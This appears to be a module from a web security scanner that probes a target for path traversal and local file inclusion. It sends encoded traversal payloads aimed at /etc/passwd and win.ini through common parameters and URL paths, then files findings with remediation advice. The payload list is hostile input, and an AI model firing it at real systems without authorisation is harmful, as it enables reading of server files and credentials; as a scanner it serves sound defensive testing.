from __future__ import annotations

from pathlib import Path
from urllib.parse import quote, urlencode

from .utils import http_request, make_finding


TRAVERSAL_PAYLOADS = [
    "../../../../etc/passwd",
    "..%2f..%2f..%2f..%2fetc%2fpasswd",
    "%2e%2e%2f%2e%2e%2fetc%2fpasswd",
    "....//....//etc/passwd",
    "..\\..\\..\\..\\windows\\win.ini",
    "/etc/passwd%00",
]

INDICATORS = [
    "root:x:0:0:", "daemon:x:1:1:", "/bin/bash", "[extensions]",
    "for 16-bit app support", "boot loader", "[fonts]",
]

PARAMS = ["file", "path", "page", "template", "include", "doc", "filename", "url", "view", "content", "load", "read"]


def _sev_to_cvss(sev: str) -> tuple[str, str]:
    return {
        "Critical": ("9.8", "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H"),
        "High": ("8.1", "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:L/A:L"),
        "Medium": ("5.3", "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:L/A:N"),
        "Low": ("3.7", "CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:L/I:N/A:N"),
        "Informational": ("0.0", "N/A"),
    }.get(sev, ("0.0", "N/A"))


def run_traversal_checks(
    target: dict,
    raw_dir: Path,
    tools: dict,
    skip: set[str],
    timeout: int,
    profile: str,
    auth=None,
) -> dict:
    results: dict = {"checks": [], "findings": [], "evidence": {}}
    base = target["url"].rstrip("/")
    findings = results["findings"]
    to = min(timeout, 20)
    aheaders = auth.headers() if auth and auth.enabled else {}
    payloads = TRAVERSAL_PAYLOADS if profile != "quick" else TRAVERSAL_PAYLOADS[:3]
    checked = 0

    # Parameter-based traversal
    for param in PARAMS:
        for payload in payloads:
            checked += 1
            u = base + "?" + urlencode({param: payload})
            r = http_request(u, headers=aheaders, timeout=to)
            low = r["body"].lower()
            hit = next((ind for ind in INDICATORS if ind.lower() in low), None)
            results["checks"].append(
                {"param": param, "payload": payload, "status": str(r["status"]), "hit": bool(hit)}
            )
            if hit:
                cvss, vector = _sev_to_cvss("High")
                findings.append(
                    make_finding(
                        fid=f"LFI-{param.upper()}",
                        title=f"Path Traversal / Local File Inclusion via `{param}`",
                        severity="High",
                        cvss=cvss,
                        cvss_vector=vector,
                        cwe="CWE-22",
                        owasp="A1:2021 Broken Access Control",
                        affected=u,
                        parameter=param,
                        description=f"A traversal payload in `{param}` returned content matching a known local file indicator (`{hit}`).",
                        evidence=r["body"][:2500],
                        impact="Read access to arbitrary server files (credentials, configs, source code), potentially leading to RCE.",
                        remediation="Validate and canonicalize file paths against an allowlisted base directory; reject `..`, URL-encoded variants, and null bytes.",
                        reference="https://owasp.org/www-community/attacks/Path_Traversal",
                    )
                )
                results["evidence"]["positive_probe"] = {"url": u, "indicator": hit}
                return results
            if checked >= (60 if profile == "full" else 30):
                break
        if checked >= (60 if profile == "full" else 30):
            break

    # Path-based traversal (path-as-is so curl does not normalize)
    for payload in payloads[:4]:
        checked += 1
        u = base + "/" + quote(payload, safe="%/\\.\\")
        r = http_request(u, headers=aheaders, timeout=to, path_as_is=True)
        low = r["body"].lower()
        hit = next((ind for ind in INDICATORS if ind.lower() in low), None)
        results["checks"].append({"path_probe": payload, "status": str(r["status"]), "hit": bool(hit)})
        if hit:
            cvss, vector = _sev_to_cvss("High")
            findings.append(
                make_finding(
                    fid="LFI-PATH",
                    title="Path Traversal in URL Path",
                    severity="High",
                    cvss=cvss,
                    cvss_vector=vector,
                    cwe="CWE-22",
                    owasp="A1:2021 Broken Access Control",
                    affected=u,
                    parameter="URL path",
                    description="A traversal sequence in the URL path returned content matching a known local file indicator.",
                    evidence=r["body"][:2500],
                    impact="Arbitrary local file read from the web server.",
                    remediation="Normalize and validate request paths at the reverse proxy and application layer.",
                    reference="https://cwe.mitre.org/data/definitions/22.html",
                )
            )
            results["evidence"]["positive_probe"] = {"url": u, "indicator": hit}
            break

    results["evidence"]["probes_performed"] = checked
    return results
